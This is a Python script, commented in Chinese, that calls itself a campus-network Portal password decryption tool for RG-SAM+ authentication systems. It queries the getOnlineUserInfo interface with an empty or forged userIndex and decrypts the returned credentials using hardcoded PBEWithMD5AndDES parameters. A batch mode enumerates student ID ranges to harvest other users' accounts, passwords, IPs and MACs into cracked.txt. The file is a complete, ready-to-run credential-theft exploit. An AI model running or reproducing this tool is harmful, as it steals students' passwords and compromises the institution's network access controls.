#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
校园网 Portal 密码解密工具 v4
================================

功能：
  1. 双击自动模式：检测校园网 → 请求 getOnlineUserInfo → 解密密码
  2. 手动模式：指定加密串 / URL / userIndex 解密
  3. 批量模式：枚举学号范围

依赖：
  pip install pyDes

用法：
  双击运行                自动 dump 当前在线用户密码
  python decode.py <hex>  直接解密 hex 密文字符串
  python decode.py -t <IP> 指定目标服务器 IP

协议分析：
  RG-SAM+ Portal 认证系统的 getOnlineUserInfo 接口在 userIndex 为空时
  返回当前在线用户的加密凭据（PBEWithMD5AndDES），密钥参数全部硬编码，
  可还原为明文密码。

参数：
  PBE密钥:  "12"（硬编码）
  Salt:     \\xc7\\x73\\x21\\x8c\\x7e\\xc8\\xee\\x99（固定）
  迭代次数: 20（固定）
"""

import json
import os
import re
import sys
import time
import urllib.parse
import urllib.request
from hashlib import md5

# ============ PBE 解密参数（全部硬编码，全国通用） ============

SALT = b'\xc7\x73\x21\x8c\x7e\xc8\xee\x99'
ITERATIONS = 20
PBE_KEY = '12'

# ============ 默认配置 ============

DEFAULT_TARGET = "[PORTAL_SERVER]"        # 替换为实际 Portal IP
BATCH_DEFAULT_IP = "[USER_IP]"      # 批量枚举时默认 IP
REQUEST_TIMEOUT = 5
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
KNOWN_MD5_PREFIX = "a3b6ed816d5bce0e2e3fa59d7fc84c7f"  # userIndex 固定前缀


# ==================== PBE 解密核心 ====================

def _derive_key() -> tuple[bytes, bytes]:
    """
    PBKDF1 密钥派生 (PBEWithMD5AndDES).
    返回 (DES_Key_8bytes, DES_IV_8bytes).
    """
    h = md5()
    h.update(PBE_KEY.encode())
    h.update(SALT)
    result = h.digest()
    for _ in range(1, ITERATIONS):
        h = md5()
        h.update(result)
        result = h.digest()
    return result[:8], result[8:]


def decrypt_pbe(hex_str: str) -> str:
    """
    PBEWithMD5AndDES 解密（依赖 pyDes）.
    
    Args:
        hex_str: hex 编码的 PBE 密文
    
    Returns:
        明文字符串
    """
    try:
        from pyDes import des, CBC
    except ImportError:
        print("[-] 需要 pyDes: pip install pyDes")
        sys.exit(1)

    key, iv = _derive_key()
    encrypted = bytes.fromhex(hex_str)
    ciph = des(key, CBC, iv)
    raw = ciph.decrypt(encrypted)
    pad = raw[-1]
    return raw[:-pad].decode('utf-8')


# ==================== 网络请求 ====================

def http_get(url: str, timeout: int = REQUEST_TIMEOUT) -> tuple[bool, str]:
    """
    通用 GET 请求，处理异常。
    
    Returns:
        (成功?, 响应文本 或 错误信息)
    """
    req = urllib.request.Request(url, headers={'User-Agent': USER_AGENT})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read().decode('utf-8', errors='replace')
            return True, body
    except Exception as e:
        return False, str(e)


def check_network() -> bool:
    """检测外网连通性（多目标探测）"""
    print("[*] 检查网络连通性...")
    for target in [
        "http://connect.rom.miui.com/generate_204",
        "http://www.baidu.com",
        "http://114.114.114.114",
    ]:
        ok, _ = http_get(target, timeout=3)
        if ok:
            print("[+] 外网连通\n")
            return True
    print("[-] 外网不通（可能未登录）\n")
    return False


# ==================== 核心逻辑 ====================

def parse_selfurl(selfurl: str) -> tuple[str | None, str | None]:
    """
    从 selfUrl 提取并解密 name/password.
    
    Returns:
        (学号, 密码) 或 (None, None)
    """
    qs = urllib.parse.parse_qs(urllib.parse.urlparse(selfurl).query)
    name_enc = qs.get('name', [''])[0]
    pwd_enc  = qs.get('password', [''])[0]

    if not name_enc or not pwd_enc:
        print("[-] selfUrl 中没有 name 或 password 参数")
        return None, None

    def _try_decrypt(label: str, data: str) -> str | None:
        if not re.match(r'^[0-9a-fA-F]+$', data):
            print(f"[-] {label} 含非 hex 字符: {repr(data)}（可能被 URL 截断）")
            return None
        try:
            return decrypt_pbe(data)
        except Exception as e:
            print(f"[-] {label} 解密失败: {e}")
            return None

    name = _try_decrypt("name_enc", name_enc)
    pwd  = _try_decrypt("pwd_enc",  pwd_enc)
    return name, pwd


def dump_user_info(data: dict) -> tuple[str | None, str | None]:
    """展示用户信息并解密密码，保存到 cracked.txt"""
    if not data:
        return None, None

    print("=" * 50)
    print("用户信息")

    fields = [
        ('result',   '状态'),
        ('userName', '用户名'),
        ('userId',   '学号'),
        ('userIp',   'IP'),
        ('userMac',  'MAC'),
        ('userGroup','用户组'),
        ('service',  '服务'),
    ]
    for key, label in fields:
        val = data.get(key)
        if val:
            print(f"  {label}: {val}")
            break  # 只打印第一个非空字段

    # 打印所有非空字段
    print()
    for key, label in fields:
        val = data.get(key)
        if val and str(val).strip():
            print(f"  {label}: {val}")

    selfurl = data.get('selfUrl', '')
    if not selfurl:
        print("\n[-] 响应中没有 selfUrl")
        return None, None

    print("\n[*] 正在解密...")
    name, pwd = parse_selfurl(selfurl)

    if name and pwd:
        # 保存到 cracked.txt
        try:
            ip  = data.get('userIp', '')
            mac = data.get('userMac', '')
            with open('cracked.txt', 'a', encoding='utf-8') as f:
                f.write(f"{name}\t{pwd}\t{ip}\t{mac}\n")
            print("\n[OK] 解密成功！")
            print(f"  账号: {name}")
            print(f"  密码: {pwd}")
            print(f"  IP:   {ip}")
            print("=" * 50)
            print("[+] 已保存到 cracked.txt")
        except Exception as e:
            print(f"\n[OK] 解密成功！")
            print(f"  账号: {name}")
            print(f"  密码: {pwd}")
            print(f"[!] 无法保存文件: {e}")
        return name, pwd
    else:
        print("[-] 解密失败（selfUrl 参数可能被截断）")
        return None, None


def build_userindex(ip: str, student_id: str = "") -> str:
    """构造 userIndex 字符串"""
    if student_id:
        return f"{KNOWN_MD5_PREFIX}_{ip}_{student_id}"
    return f"{KNOWN_MD5_PREFIX}_{ip}"


# ==================== 模式：自动 dump ====================

def auto_dump(target_ip: str = DEFAULT_TARGET):
    """
    自动模式：检测网络 → 请求接口 → 解密并显示
    
    Args:
        target_ip: Portal 服务器 IP
    """
    print(f"\n[*] 自动模式 | 目标: {target_ip}")

    # 1. 检测外网
    online = check_network()

    # 2. 请求 Portal 接口
    portal_base = f"http://{target_ip}/eportal/InterFace.do?method=getOnlineUserInfo"
    print(f"[*] 连接 Portal: {portal_base}")
    ok, body = http_get(portal_base, timeout=REQUEST_TIMEOUT)
    if not ok:
        print(f"[-] Portal 不可达: {body}")
        if not online:
            print("[-] 外网也不通，请先连校园网")
        return

    print("[+] Portal 可达")

    # 3. 空 userIndex 请求
    url = f"{portal_base}&userIndex="
    ok, body = http_get(url, timeout=REQUEST_TIMEOUT)
    if not ok:
        print(f"[-] 请求失败: {body}")
        return

    # 4. 解析 JSON
    try:
        data = json.loads(body)
    except json.JSONDecodeError:
        print(f"[-] JSON 解析失败\n原始响应:\n{body[:300]}")
        return

    # 5. 解密展示
    dump_user_info(data)


# ==================== 模式：批量枚举 ====================

def batch_enum(base_url: str, start_id: int, end_id: int, user_ip: str = BATCH_DEFAULT_IP):
    """
    批量枚举学号范围
    
    Args:
        base_url: getOnlineUserInfo 基础 URL
        start_id: 起始学号
        end_id:   结束学号
        user_ip:  构造 userIndex 用的 IP
    """
    print(f"[*] 批量枚举: {start_id} -> {end_id} | IP: {user_ip}")
    found = 0

    for sid in range(start_id, end_id + 1):
        student_id = str(sid)
        ui = build_userindex(user_ip, student_id)
        url = f"{base_url}&userIndex={urllib.parse.quote(ui)}"

        ok, body = http_get(url, timeout=REQUEST_TIMEOUT)
        if ok:
            try:
                data = json.loads(body)
                if data and 'userName' in data:
                    found += 1
                    print(f"\n[+] 学号 {student_id} 命中")
                    dump_user_info(data)
            except json.JSONDecodeError:
                pass

        time.sleep(1.5)  # 礼貌延迟

    print(f"\n[*] 枚举完成，共找到 {found} 条记录")


# ==================== CLI 入口 ====================

def print_banner():
    print("=" * 50)
    print("  校园网 Portal 密码解密工具 v4")
    print("  getOnlineUserInfo → selfUrl → PBE 解密")
    print("=" * 50)


def print_usage():
    print("用法:")
    print("  decode.py                          自动 dump 当前在线用户密码")
    print("  decode.py -t <IP>                  指定目标服务器")
    print("  decode.py <name_enc> <pwd_enc>     直接解密两个 hex 串")
    print("  decode.py <selfUrl>                解析 selfUrl")
    print("  decode.py <URL> [-u <userIndex>]   请求接口并解密")
    print("  decode.py batch <URL> <start> <end> 批量枚举学号范围")


def pause_exit():
    """暂停（防止双击时 CMD 自动关闭）"""
    print("\n按回车键退出...")
    try:
        input()
    except:
        pass


def main():
    # 处理 stdout 编码（Python 3.7+ 支持 reconfigure）
    try:
        if sys.stdout.encoding and sys.stdout.encoding.upper() not in ('UTF-8', 'UTF8'):
            sys.stdout.reconfigure(encoding='utf-8')
    except Exception:
        pass  # 低版本 Python 忽略

    # 无参数 → 自动模式
    if len(sys.argv) < 2 or sys.argv[1] in ('-h', '--help', '/?'):
        print_banner()
        if len(sys.argv) < 2:
            auto_dump(DEFAULT_TARGET)
        else:
            print_usage()
        pause_exit()
        return

    args = sys.argv[1:]

    # -t <IP> 指定目标
    target = DEFAULT_TARGET
    if '-t' in args:
        idx = args.index('-t')
        if idx + 1 < len(args):
            target = args[idx + 1]
            args = args[:idx] + args[idx + 2:]

    # batch 模式
    if args[0] == 'batch' and len(args) >= 4:
        base_url, start, end = args[1], int(args[2]), int(args[3])
        batch_enum(base_url, start, end)
        return

    # 两个 hex 参数 → 直接解密
    if len(args) >= 2 and not args[0].startswith('http'):
        name_enc, pwd_enc = args[0], args[1]
        try:
            name = decrypt_pbe(name_enc)
            pwd  = decrypt_pbe(pwd_enc)
            print("\n[OK] 解密结果:")
            print(f"  账号: {name}")
            print(f"  密码: {pwd}")
        except Exception as e:
            print(f"[-] 解密失败: {e}")
        pause_exit()
        return

    # URL 模式
    url = args[0]
    user_index = None

    # 解析 -u 参数
    if '-u' in args:
        idx = args.index('-u')
        if idx + 1 < len(args):
            user_index = args[idx + 1]

    # 从 URL 提取 userIndex
    parsed = urllib.parse.urlparse(url)
    qs = urllib.parse.parse_qs(parsed.query)
    if not user_index:
        user_index = qs.get('userIndex', [None])[0]

    # 构造完整 URL
    if user_index:
        full_url = url if 'userIndex=' in url else f"{url}{'&' if '?' in url else '?'}userIndex={urllib.parse.quote(user_index)}"
    else:
        full_url = url

    # 判断是接口还是 selfUrl
    if 'InterFace.do' in full_url:
        ok, body = http_get(full_url, timeout=10)
        if ok:
            try:
                data = json.loads(body)
                dump_user_info(data)
            except json.JSONDecodeError:
                print(f"[-] JSON 解析失败:\n{body[:300]}")
        else:
            print(f"[-] 请求失败: {body}")
    else:
        # 当作 selfUrl 直接解析
        name, pwd = parse_selfurl(full_url)
        if name and pwd:
            print("\n[OK] 解密结果:")
            print(f"  账号: {name}")
            print(f"  密码: {pwd}")

    pause_exit()


if __name__ == '__main__':
    main()
